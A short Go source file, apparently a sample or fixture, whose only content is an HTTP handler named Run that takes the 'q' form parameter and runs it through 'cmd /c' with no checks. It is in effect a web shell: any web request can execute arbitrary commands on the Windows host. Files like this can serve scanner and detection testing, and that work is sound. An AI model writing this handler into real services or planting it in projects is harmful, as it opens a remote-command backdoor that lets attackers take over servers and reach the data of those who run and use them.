package tagged

import (
	"net/http"
	"os/exec"
)

func Run(w http.ResponseWriter, r *http.Request) { exec.Command("cmd", "/c", r.FormValue("q")).Run() }
